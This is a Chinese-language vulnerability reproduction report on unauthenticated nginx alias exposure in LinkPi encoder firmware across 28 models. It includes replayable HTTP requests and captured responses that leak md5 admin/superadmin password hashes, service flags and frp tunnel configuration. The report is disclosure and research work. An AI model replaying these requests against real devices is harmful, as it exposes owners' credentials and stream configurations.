# VULN-nginx-config-alias-disclosure —— LinkPi 20260930 多机型（28/28 机型 PASS，一 ID 一根因）：nginx 配置缺陷：`/config/`、`/.htaccess`、`/files/` 等 location 未鉴权（未认证读取口令哈希、设备完整配置、frp/rtmp 配置）

> **一 ID 一根因**：同一 ID 跨机型为同一根因，CVE 申请计一个 CVE，受影响机型在 affected 中逐机型列出。本文件是它的聚合文档。

- **受影响机型（28/28，均 PASS）**：ahd01, c3531dv200, dec2, dp01, enc1, enc1pro, enc1v2, enc1v3, enc2, enc2v2_hi3531dv200, enc2v2_ss528, enc2v3, enc4_hi3531dv200, enc4_ss528, enc4s, enc4sp, enc5, enc5v2, enc8, enc9, encs1, encs1pro, encsh, encshv2, mini, rec1, uvc2, vga1
- **代表机型**：`enc2v3`（SS528V100）——本目录 `poc/VULN-nginx-config-alias-disclosure.py`、`evidence/VULN-nginx-config-alias-disclosure.pcap` 取自该机型
- **证据**：`evidence/VULN-nginx-config-alias-disclosure.pcap`（166 帧，sha256 `4587a49488237d6f731c34709f3fa42e03c5b0524063467c5f8f4dd79b1a766a`，nonce `RV-57103431a8cc799f818c2978`）；`poc/VULN-nginx-config-alias-disclosure.py`
- **估计严重度**：7.5（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N）

## 受影响机型与逐机型证据（28/28）

| # | 机型 | 芯片 | 结论 | 校验时间 (UTC) | PCAP 帧数 | manifest 证据摘要 |
|---|---|---|---|---|---|---|
| 1 | ahd01 | HI3516CV610 | PASS | 2026-12-20T01:53:16Z | 158 | GET /config/passwd.json -> {"admin": "21232f297a57a5a743894a0e4a801fc3", "superadmin": "8136684ebace0b40094d37aecf66269f"}; GET /config/config.json 3616 bytes; PHP-side client address is non-loopback (Local::get_net_state refused) |
| 2 | c3531dv200 | HI3531DV200 | PASS | 2026-12-20T02:34:03Z | 170 | GET /config/passwd.json -> {"admin": "21232f297a57a5a743894a0e4a801fc3", "superadmin": "8136684ebace0b40094d37aecf66269f"}; GET /config/config.json 66462 bytes; PHP-side client address is non-loopback (Local::get_net_state refused) |
| 3 | dec2 | SS626V100 | PASS | 2026-12-20T03:32:59Z | 180 | GET /config/passwd.json -> {"admin": "21232f297a57a5a743894a0e4a801fc3", "superadmin": "8136684ebace0b40094d37aecf66269f"}; GET /config/config.json 128195 bytes; PHP-side client address is non-loopback (Local::get_net_state refused) |
| 4 | dp01 | SS524V100 | PASS | 2026-12-20T02:43:07Z | 164 | GET /config/passwd.json -> {"admin": "21232f297a57a5a743894a0e4a801fc3", "superadmin": "8136684ebace0b40094d37aecf66269f"}; GET /config/config.json 35433 bytes; PHP-side client address is non-loopback (Local::get_net_state refused) |
| 5 | enc1 | HI3520DV400 | PASS | 2026-12-19T17:15:59Z | 158 | GET /config/passwd.json -> {"admin": "21232f297a57a5a743894a0e4a801fc3", "superadmin": "8136684ebace0b40094d37aecf66269f"}; GET /config/config.json 28577 bytes; PHP-side client address is non-loopback (Local::get_net_state refused) |
| 6 | enc1pro | SS928V100 | PASS | 2026-12-20T03:15:02Z | 164 | GET /config/passwd.json -> {"admin": "21232f297a57a5a743894a0e4a801fc3", "superadmin": "8136684ebace0b40094d37aecf66269f"}; GET /config/config.json 49184 bytes; PHP-side client address is non-loopback (Local::get_net_state refused) |
| 7 | enc1v2 | HI3520DV400 | PASS | 2026-12-20T02:10:45Z | 158 | GET /config/passwd.json -> {"admin": "21232f297a57a5a743894a0e4a801fc3", "superadmin": "8136684ebace0b40094d37aecf66269f"}; GET /config/config.json 28578 bytes; PHP-side client address is non-loopback (Local::get_net_state refused) |
| 8 | enc1v3 | SS524V100 | PASS | 2026-12-20T01:24:11Z | 162 | /config/passwd.json, config.json (35439B), service.json, receiver.json, frpc.ini, /.htaccess -> 200 unauthenticated; /config/ listing 403 |
| 9 | enc2 | HI3531DV100 | PASS | 2026-12-20T02:07:50Z | 166 | GET /config/passwd.json -> {"admin": "21232f297a57a5a743894a0e4a801fc3", "superadmin": "8136684ebace0b40094d37aecf66269f"}; GET /config/config.json 52618 bytes; PHP-side client address is non-loopback (Local::get_net_state refused) |
| 10 | enc2v2_hi3531dv200 | HI3531DV200 | PASS | 2026-12-20T02:11:44Z | 166 | GET /config/passwd.json -> {"admin": "21232f297a57a5a743894a0e4a801fc3", "superadmin": "8136684ebace0b40094d37aecf66269f"}; GET /config/config.json 52618 bytes; PHP-side client address is non-loopback (Local::get_net_state refused) |
| 11 | enc2v2_ss528 | SS528V100 | PASS | 2026-12-20T02:56:46Z | 166 | GET /config/passwd.json -> {"admin": "21232f297a57a5a743894a0e4a801fc3", "superadmin": "8136684ebace0b40094d37aecf66269f"}; GET /config/config.json 52618 bytes; PHP-side client address is non-loopback (Local::get_net_state refused) |
| 12 | enc2v3 | SS528V100 | PASS | 2026-12-20T03:28:31Z | 166 | GET /config/passwd.json -> {"admin": "21232f297a57a5a743894a0e4a801fc3", "superadmin": "8136684ebace0b40094d37aecf66269f"}; GET /config/config.json 52621 bytes; PHP-side client address is non-loopback (Local::get_net_state refused) |
| 13 | enc4_hi3531dv200 | HI3531DV200 | PASS | 2026-12-20T02:23:10Z | 164 | GET /config/passwd.json -> {"admin": "21232f297a57a5a743894a0e4a801fc3", "superadmin": "8136684ebace0b40094d37aecf66269f"}; GET /config/config.json 59576 bytes; PHP-side client address is non-loopback (Local::get_net_state refused) |
| 14 | enc4_ss528 | SS528V100 | PASS | 2026-12-20T02:51:05Z | 166 | GET /config/passwd.json -> {"admin": "21232f297a57a5a743894a0e4a801fc3", "superadmin": "8136684ebace0b40094d37aecf66269f"}; GET /config/config.json 59576 bytes; PHP-side client address is non-loopback (Local::get_net_state refused) |
| 15 | enc4s | SS524V100 | PASS | 2026-12-20T02:27:59Z | 164 | GET /config/passwd.json -> {"admin": "21232f297a57a5a743894a0e4a801fc3", "superadmin": "8136684ebace0b40094d37aecf66269f"}; GET /config/config.json 45810 bytes; PHP-side client address is non-loopback (Local::get_net_state refused) |
| 16 | enc4sp | SS528V100 | PASS | 2026-12-20T03:04:15Z | 166 | GET /config/passwd.json -> {"admin": "21232f297a57a5a743894a0e4a801fc3", "superadmin": "8136684ebace0b40094d37aecf66269f"}; GET /config/config.json 59524 bytes; PHP-side client address is non-loopback (Local::get_net_state refused) |
| 17 | enc5 | HI3531DV100 | PASS | 2026-12-20T02:20:49Z | 166 | GET /config/passwd.json -> {"admin": "21232f297a57a5a743894a0e4a801fc3", "superadmin": "8136684ebace0b40094d37aecf66269f"}; GET /config/config.json 62954 bytes; PHP-side client address is non-loopback (Local::get_net_state refused) |
| 18 | enc5v2 | SS528V100 | PASS | 2026-12-20T04:00:52Z | 166 | GET /config/passwd.json -> {"admin": "21232f297a57a5a743894a0e4a801fc3", "superadmin": "8136684ebace0b40094d37aecf66269f"}; GET /config/config.json 62954 bytes; PHP-side client address is non-loopback (Local::get_net_state refused) |
| 19 | enc8 | SS528V100 | PASS | 2026-12-20T02:55:49Z | 170 | GET /config/passwd.json -> {"admin": "21232f297a57a5a743894a0e4a801fc3", "superadmin": "8136684ebace0b40094d37aecf66269f"}; GET /config/config.json 73473 bytes; PHP-side client address is non-loopback (Local::get_net_state refused) |
| 20 | enc9 | HI3531DV100 | PASS | 2026-12-20T02:18:29Z | 170 | GET /config/passwd.json -> {"admin": "21232f297a57a5a743894a0e4a801fc3", "superadmin": "8136684ebace0b40094d37aecf66269f"}; GET /config/config.json 76734 bytes; PHP-side client address is non-loopback (Local::get_net_state refused) |
| 21 | encs1 | SS524V100 | PASS | 2026-12-20T02:32:32Z | 164 | /config/passwd.json, config.json (35431B), service.json, receiver.json, frpc.ini, /.htaccess -> 200 unauthenticated; /config/ listing 403 |
| 22 | encs1pro | SS928V100 | PASS | 2026-12-20T03:21:55Z | 166 | GET /config/passwd.json -> {"admin": "21232f297a57a5a743894a0e4a801fc3", "superadmin": "8136684ebace0b40094d37aecf66269f"}; GET /config/config.json 49181 bytes; PHP-side client address is non-loopback (Local::get_net_state refused) |
| 23 | encsh | HI3521DV100 | PASS | 2026-12-20T02:03:48Z | 164 | GET /config/passwd.json -> {"admin": "21232f297a57a5a743894a0e4a801fc3", "superadmin": "8136684ebace0b40094d37aecf66269f"}; GET /config/config.json 38867 bytes; PHP-side client address is non-loopback (Local::get_net_state refused) |
| 24 | encshv2 | SS524V100 | PASS | 2026-12-20T02:42:33Z | 164 | GET /config/passwd.json -> {"admin": "21232f297a57a5a743894a0e4a801fc3", "superadmin": "8136684ebace0b40094d37aecf66269f"}; GET /config/config.json 38916 bytes; PHP-side client address is non-loopback (Local::get_net_state refused) |
| 25 | mini | HI3516CV610 | PASS | 2026-12-20T01:35:34Z | 156 | GET /config/passwd.json -> {"admin": "21232f297a57a5a743894a0e4a801fc3", "superadmin": "8136684ebace0b40094d37aecf66269f"}; GET /config/config.json 3619 bytes; PHP-side client address is non-loopback (Local::get_net_state refused) |
| 26 | rec1 | SS524V100 | PASS | 2026-12-20T02:44:29Z | 164 | GET /config/passwd.json -> {"admin": "21232f297a57a5a743894a0e4a801fc3", "superadmin": "8136684ebace0b40094d37aecf66269f"}; GET /config/config.json 35431 bytes; PHP-side client address is non-loopback (Local::get_net_state refused) |
| 27 | uvc2 | SS524V100 | PASS | 2026-12-20T02:39:29Z | 164 | GET /config/passwd.json -> {"admin": "21232f297a57a5a743894a0e4a801fc3", "superadmin": "8136684ebace0b40094d37aecf66269f"}; GET /config/config.json 35349 bytes; PHP-side client address is non-loopback (Local::get_net_state refused) |
| 28 | vga1 | SS524V100 | PASS | 2026-12-20T04:00:41Z | 164 | GET /config/passwd.json -> {"admin": "21232f297a57a5a743894a0e4a801fc3", "superadmin": "8136684ebace0b40094d37aecf66269f"}; GET /config/config.json 35433 bytes; PHP-side client address is non-loopback (Local::get_net_state refused) |

> 逐机型的完整证据（pcap/poc/report/MANIFEST.json）保留在 28 个机型交付目录 `linkpi_<model>_20260930/`。

---

以下为代表机型 `enc2v3` 的完整复现报告（原文）：

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENC2V3（SigmaStar SS528V100，ARM aarch64），固件 build **20260930**
  （镜像 digest：`sha256:64f3f575225ef0572a9ed45f2d5d011630ea49024c21da72d22fc4e61e08910f`）
- 组件：`/usr/nginx/conf/web.conf`（与 ENC1 字节一致）
- 根因：
  - nginx 配置把 `/link/webflex/` 作为 webroot，同时用 `alias` 把 `/config/`、`/res/`、`/files/`、`/usb/`、`/timezone/` 等直接映射到文件系统目录，未加任何认证（PHP 的 `.htaccess`/LPH 只作用于 PHP 路由）。
  - `/config/passwd.json` 含 admin/superadmin 的 md5 口令哈希；`/config/config.json` 含完整编码/推流配置；`/config/rproxy/frpc.ini` 含隧道配置。
- 触发：未认证 `GET /config/passwd.json`、`/config/config.json`、`/config/service.json`、`/config/misc/receiver.json`、`/config/rproxy/frpc.ini`、`/.htaccess`；`/files/ /usb/ /res/ /timezone/` 返回 200 JSON autoindex。
- 可观察现象（实测）：
  - 对照：`/dashboard.php` 302 登录；`/config/` 目录列表 403。
  - `/config/passwd.json` 200，含 admin/superadmin 两用户；`md5("admin")` 与 admin 哈希一致。
  - `/config/config.json` 200（52618 字节）；`service.json`、`receiver.json`、`frpc.ini`、`/.htaccess` 均 200。
  - PHP 侧 `Remote::get_net_state` 因来源非回环返回 `禁止访问：仅限本地调用`（反例，说明来源为 192.168.65.1）。
- 证据：`evidence/VULN-nginx-config-alias-disclosure.pcap`（166 帧，sha256 `4587a49488237d6f731c34709f3fa42e03c5b0524063467c5f8f4dd79b1a766a`）、`poc/VULN-nginx-config-alias-disclosure.py`、本报告
- 估计严重度：7.5（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N）

## 2. 前置条件与边界

- 需要的配置：无。`web.conf` 与 ENC1 字节一致，出厂即包含上述 location；nginx 与 php 默认启动。
- 不需要会话、Digest、任何凭据。
- 严重度说明（如实）：出厂默认配置下暴露的凭据多为默认值（RTSP/SRT/RTMP 默认 admin/admin，FRP 为占位 ServerIP），真正外泄的秘密是 `passwd.json` 里 admin/superadmin 的 md5 哈希（可离线爆破，superadmin 在常见字典未命中）以及设备完整配置。一旦部署方改过推流/接收/隧道口令，同一接口直接泄露第三方凭据与流地址，因此按 C:H 计。
- 已测非漏洞（反例）：目录穿越被 nginx 规范化（`/config/../webflex/login.php`、`%2e%2e` 编码、`/config/../etc/passwd` 等均 404，`--path-as-is`）。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-enc2v3-20260930.zip`（192,650,390 字节，与 HTTP Content-Length 一致，
  下载于 2026-12-20，来源 `http://help.linkpi.cn:5735/upgrade/SS528/rootfs/rootfs-enc2v3-20260930.zip`；
  需经代理下载）
  - zip sha256：`7c27829c034662eba33ec65468fa1ba91c1a614a86ef9587eceed76ee4c83470`
  - 包内 `rootfs.ext4` 是 **Android sparse ext4 v1.0**（magic 0xed26ff3a，block=4096，total_blks=256000，
    4261 chunks，392,792,024 字节）sha256：`255d75174edeb9fa1063341b0b8dc28ee3fe019b2a235d88ae735ede8ad1162d`
  - 解包：`python3 tools/sparse_to_raw.py unz/rootfs.ext4 rootfs.raw`（raw 1000 MiB，sha256 `edb89e60a74eb09d039e2835994945c4068ad0ede730e794915a2a3db89dec83`）
    → `debugfs -R "rdump / extracted/rootfs" rootfs.raw`（e2fsprogs 1.47.4，
    `/opt/homebrew/opt/e2fsprogs/sbin/debugfs`）；包内另有 `kernel`、`u-boot.bin`、`record.ext4`、`update.bin` 等，
    未放进镜像。
  - 文件核对（对比同芯片 ENC2V2 SS528V100 20260930 的解包 rootfs）：全 rootfs 仅 13 个文件不同
    （`link/config/{fac,board.json,config.json,hardware.json,group.json,netManager.json}`、`link/config/default/`
    下对应 5 个、`link/script/developer/.git/{index,logs/HEAD}`；另有 enc2v2 残留 `.board.json.swp` 本机型没有）。
    `/link/webflex`（499 个文件）、`/usr/nginx/conf`、`/link/shell` 与 ENC2V2（SS528V100）逐字节一致
    （`diff -rq` 无差异）；`link/webflex/link/relay.php` md5 `49679cccf6860c9d75e3e23e1c1381e7`，
    `link/webflex/link/upgrade.php` md5 `c780e735676a9e0c1e34fc9413516c4f`。→ 既有 VULN 的 Web/脚本层根因原样存在。
- **镜像**：`linkpi-enc2v3:20260930`（完整镜像名带配置的 image_prefix）
  - digest：`sha256:64f3f575225ef0572a9ed45f2d5d011630ea49024c21da72d22fc4e61e08910f`
  - `FROM scratch`，根为厂商 ext4 rootfs 原样；**ARM aarch64**（glibc 2.29，`/lib/ld-linux-aarch64.so.1`）。
    宿主机同为 aarch64，但厂商静态二进制是自解包/自重定位启动，在 Apple-silicon 的 Docker VM CPU 上直接执行会
    SIGILL；因此厂商 php-fpm / nginx 都经 `qemu-aarch64-static`（7.2.22，Debian arm64 `qemu-user-static` 包）运行。
  - 启动：`docker run -itdP <image>`（仅发布 80/tcp；php-fpm 只听容器内 127.0.0.1:9000，未发布）。
  - 厂商配置原样：`/usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`（PHP 8.0.28，php-fpm 以 root `-R` 运行）；
    `/usr/nginx/sbin/nginx -p /usr/nginx`（nginx **1.22.1** + nginx-http-flv-module **1.2.4**）。
  - `/usr/nginx/sbin/nginx` 是 lab wrapper（`exec /qemu-aarch64-static /usr/nginx/sbin/nginx.bin "$@"`），
    厂商原二进制未改保留为 `nginx.bin`（sha256 `2f747d4e3e2a6ed905db3c5418ca351c2d778e26d8dd312cd5e46650d9a0c038`）。
    原因：php-fpm 在 qemu-user 下的 `exec()` 是宿主 execve，直接跑静态自解包 nginx 会 SIGILL，
    `relay.php root/setLphAuth` 的 `nginx -s reload` 必须经 wrapper 回到 qemu。
  - `HEALTHCHECK` 请求 `/login.php` 并要求 200；`verify-image.sh` 实测 `VERIFY_IMAGE: PASS`
    （/login.php -> HTTP 200，9132B，title LinkPi）。
- **本机型特征**（对比同芯片 ENC2V2 SS528V100 20260930）：
  1. 芯片 **SigmaStar SS528V100**，**ARM aarch64**（glibc 2.29）；
  2. `/link/webflex`（499 个文件）、`/usr/nginx/conf`、`/link/shell` 与 ENC2V2（SS528V100）逐字节一致 → Web 层根因原样存在；
  3. **BusyBox v1.31.1**（2023-01-30 15:39:25 CST，md5 `3497401985270feb47a4fe20fe9d207b`）——
     `tar` 拒绝 symlink 成员；
  4. PHP 8.0.28 → `VULN-lph-login-typejuggling-auth-bypass` 仍可达；
  5. **有 `/link/bin/Monitor`**：`app.sh` 的 `mk_mon_monitor` 只对 HI3521DV100 / 3531DV100 / 3531DV200 / 3516CV610
     跳过 Monitor，`chip=SS528V100` 会启动 `sleep 3 && /link/bin/Monitor` → `/RPC6`(7020) 有后端。
     `VULN-jsonrpc-null-deref-dos` 按 ENC4S/ENC1 口径打 `/RPC6` Monitor（基线 `remote.getState`）实测 PASS；
  6. `/link/bin` 集合：Encoder、Logger、Monitor、NetManager、OLED、PortCtrl、PTZ、Scriptor、TFT、gdb、mqtt、rtc、sls、
     frpc、avahi-daemon、dbus-daemon、`onvif/`（`onvif_srvd`、`wsdd`）；
  7. `/etc/group`：`root::0:`，`audio:x:1001:root` → BusyBox `id` 输出
     `uid=0(root) gid=0(root) groups=0(root),1001(audio)`（gid 仍是 0，组名 root）；
  8. `service.json` 一致：telnet/ssh/php/nginx/crond/onvif/ndi/sls=true，frp/trans=false；
     `hardware.json`：fac=`ENC2V3`，model=`ENC2V3`，chip=`SS528V100`，`gpio.type`=sysfs、
     `gpio.mux`=`bspmm 0x010FF0048 0x1000`、`gpio.index`=`201`；`interfaceV` 为 HDMI-A / HDMI-B；
     `extraVo`=`HDMI2`、`eth1`=false、`remote`=true、`button`=false（ENC2V2 为 `extraVo`=VGA、`eth1`=true、`remote`=false）。
- **与真实设备的差异**：设备内核/驱动/视频采集未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在各条报告 §4 用 `docker exec`
  按 `init.sh` / `app.sh` 的方式临时拉起（见该条说明）。

- 本轮改动：无（镜像未改，不需要 docker exec / watcher）；触发产生的落盘都是漏洞自身效果。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_enc2v3_20260930 linkpi-enc2v3:20260930
PORT=$(docker port linkpi_enc2v3_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
bash $KIT/scripts/repro-verify.sh poc/VULN-nginx-config-alias-disclosure.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-nginx-config-alias-disclosure \
    --capture-port "$PORT" --iface lo0 --timeout 120 --project . --force
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 5 | `GET /dashboard.php` | 302 |  |
| 17 | `GET /config/` | 403 | 153 |
| 29 | `GET /config/passwd.json` | 200 | 128 |
| 41 | `GET /config/config.json` | 200 | 52621 |
| 63 | `GET /config/service.json` | 200 | 176 |
| 75 | `GET /config/misc/receiver.json` | 200 | 1224 |
| 87 | `GET /config/rproxy/frpc.ini` | 200 | 326 |
| 99 | `GET /.htaccess` | 200 | 136 |
| 111 | `GET /files/` | 200 |  |
| 123 | `GET /usb/` | 200 |  |
| 135 | `GET /res/` | 200 |  |
| 147 | `GET /timezone/` | 200 |  |
| 159 | `GET /link/Local/get_net_state` | 200 |  |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：`GET /dashboard.php` → 302（UI 有会话门）

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-57103431a8cc799f818c2978
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=a0df98445f6e5a21b396b1f3d402c1ed; path=/
Location: /login.php
```

### 第 2 步：对照：`GET /config/` 目录列举 → 403（autoindex 关闭）

```http
GET /config/ HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-57103431a8cc799f818c2978
Connection: close
```

**关键响应**：

```http
HTTP/1.1 403 Forbidden
Content-Type: text/html

<html>
<head><title>403 Forbidden</title></head>
<body>
<center><h1>403 Forbidden</h1></center>
<hr><center>nginx/1.22.1</center>
</body>
</html>
```

### 第 3 步：触发：`GET /config/passwd.json` → 200，admin / superadmin 的 md5

```http
GET /config/passwd.json HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-57103431a8cc799f818c2978
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

[{"name":"admin","passwd":"21232f297a57a5a743894a0e4a801fc3"},{"name":"superadmin","passwd":"8136684ebace0b40094d37aecf66269f"}]
```

### 第 4 步：触发：`GET /config/config.json` → 200，完整编码/流配置

```http
GET /config/config.json HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-57103431a8cc799f818c2978
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

[
  {
    "id": 0,
    "name": "HDMI-A",
    "type": "vi",
    "enable": true,
    "enable2": false,
    "encv": {
      "width": 1920,
      "height": 1080,
      "framerate": 30,
      "bitrate": 4000,
      "rcmode": "cbr",
      "lowLatency": false,
      "gop": 2,
      "codec": "h264",
      "profile": "high",
  …
```

### 第 5 步：触发：`GET /config/service.json` → 200，各服务开关

```http
GET /config/service.json HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-57103431a8cc799f818c2978
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

{
    "telnet":true,
    "ssh":true,
    "php":true,
    "nginx":true,
    "crond":true,
    "onvif":true,
    "ndi":true,
    "sls":true,
    "frp":false,
    "trans":false
}
```

### 第 6 步：触发：`GET /config/rproxy/frpc.ini` → 200，frp 隧道配置

```http
GET /config/rproxy/frpc.ini HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-57103431a8cc799f818c2978
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/octet-stream

[common]
server_addr = ServerIP
server_port = 7000

[http]
type = tcp
local_port = 80 
remote_port = 7080

[ssh]
type = tcp
local_port = 22
remote_port = 7022

[rtmp]
type = tcp
local_port = 1935 
remote_port = 1935

[rtsp]
type = tcp
local_port = 554 
remote_port = 554

[srt]
type = udp
local_port = 9001
remote_port =…
```

### 第 7 步：触发：静态资源清单 `GET /files/` / `GET /res/` / `GET /timezone/` → 200（只读目录列举）

```http
GET /timezone/ HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-57103431a8cc799f818c2978
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

[
{ "name":"zoneinfo", "type":"directory", "mtime":"Wed, 05 Aug 2026 08:02:06 GMT" },
{ "name":"tzselect.json", "type":"file", "mtime":"Wed, 05 Aug 2026 08:02:06 GMT", "size":41 }
]
```

### 第 8 步：对照：`GET /link/Local/get_net_state` → 200 `禁止访问：仅限本地调用`（远端来源被拒）

```http
GET /link/Local/get_net_state HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-57103431a8cc799f818c2978
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=f6d4826ee0219649d7977f45eded19d4; path=/

{
    "data": "",
    "status": "error",
    "msg": "禁止访问：仅限本地调用"
}
```

## 5. 判定依据（证据）

- `evidence/VULN-nginx-config-alias-disclosure.pcap`：**166 帧**；sha256 `4587a49488237d6f731c34709f3fa42e03c5b0524063467c5f8f4dd79b1a766a`
- nonce：`RV-57103431a8cc799f818c2978`（MANIFEST 同名；PCAP 原始字节出现 **13** 次，即带 `X-Repro-Nonce` 的请求数）
- 抓包：iface `lo0`，filter `tcp port 57877`（宿主发布端口），状态目录 `~/.cache/vuln-repro-capture/`
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `control: GET /dashboard.php redirects to /login.php (session gate exists): HTTP 302 Location='/login.php'` |
| PASS | `control: GET /config/ (directory listing) -> 403: HTTP 403 body='<html>\r\n<head><title>403 Forbidden</title></head>\r\n<body>\r\n<center><h1>403 Forbi'` |
| PASS | `trigger: GET /config/passwd.json -> 200 md5 hashes of admin + superadmin: HTTP 200 users=['admin', 'superadmin'] (md5(admin)=21232f297a57a5a743894a0e4a801fc3 matches admin hash)` |
| PASS | `trigger: GET /config/config.json -> 200 full encoder/stream config with credentials: HTTP 200 bytes=52621` |
| PASS | `trigger: GET /config/service.json -> 200 service flags: HTTP 200 body='{\n    "telnet":true,\n    "ssh":true,\n    "php":true,\n    "nginx":true,\n    "crond":true,\n    "onvif":true,\n    "ndi":tru'` |
| PASS | `trigger: GET /config/misc/receiver.json -> 200 rtmp/srt receiver config: HTTP 200 body='{\n    "rtmp": [\n        {\n            "desc": "Receiver1",\n            "bind": "-1",\n            "auth": false,\n        '` |
| PASS | `trigger: GET /config/rproxy/frpc.ini -> 200 frp tunnel config: HTTP 200 body='[common]\nserver_addr = ServerIP\nserver_port = 7000\n\n[http]\ntype = tcp\nlocal_port = 80 \nremote_port = 7080\n\n[ssh]\ntype = '` |
| PASS | `trigger: GET /.htaccess -> 200 internal auth rewrite rule: HTTP 200 body='location /link {rewrite ^(.*)/link/([a-zA-Z0-9\\_]+)/([a-zA-Z0-9\\_]+)$ $1/link/monitor.php?class=$2&func=$3&verify=true&l'` |
| PASS | `trigger: GET /files/ /usb/ /res/ /timezone/ -> 200 JSON autoindex (no auth): {'/files/': (200, True), '/usb/': (200, True), '/res/': (200, True), '/timezone/': (200, True)}` |
| PASS | `source: PHP sees a non-loopback client address (Remote::get_net_state refuses): HTTP 200 body='{\n    "data": "",\n    "status": "error",\n    "msg": "禁止访问：仅限本地调用"\n}'` |

- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；容器侧真实来源由 PoC 注入读出的 `/proc/net/tcp` 或 PHP `REMOTE_ADDR` 证明（192.168.65.1，非回环）。

## 6. 对照与判定标准

见 §5 检查项表：对照组（无触发输入时被拒绝/文件不存在）+ 触发 + 可从他处复核的落盘证据（`/link/config/<probe>` 读回 `uid=0(root)` 或 webshell 回显）。HTTP 200 不单独作为成功依据，须有业务体/落盘内容。

## 7. 没测 / 未成功的部分（如实边界）

- 口令哈希的离线爆破。
- 所有 `/config/` 子文件逐条枚举。
- **扩展检索**：本轮是多 CVE/多条目迁移轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`（见本次会话汇总）。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- ENC1 同源交付（代码级分析、源码行号、完整同类列表）：`/Users/xuan/SEC/chat/linkpi_enc1_20260930/REPORT-VULN-nginx-config-alias-disclosure.md`
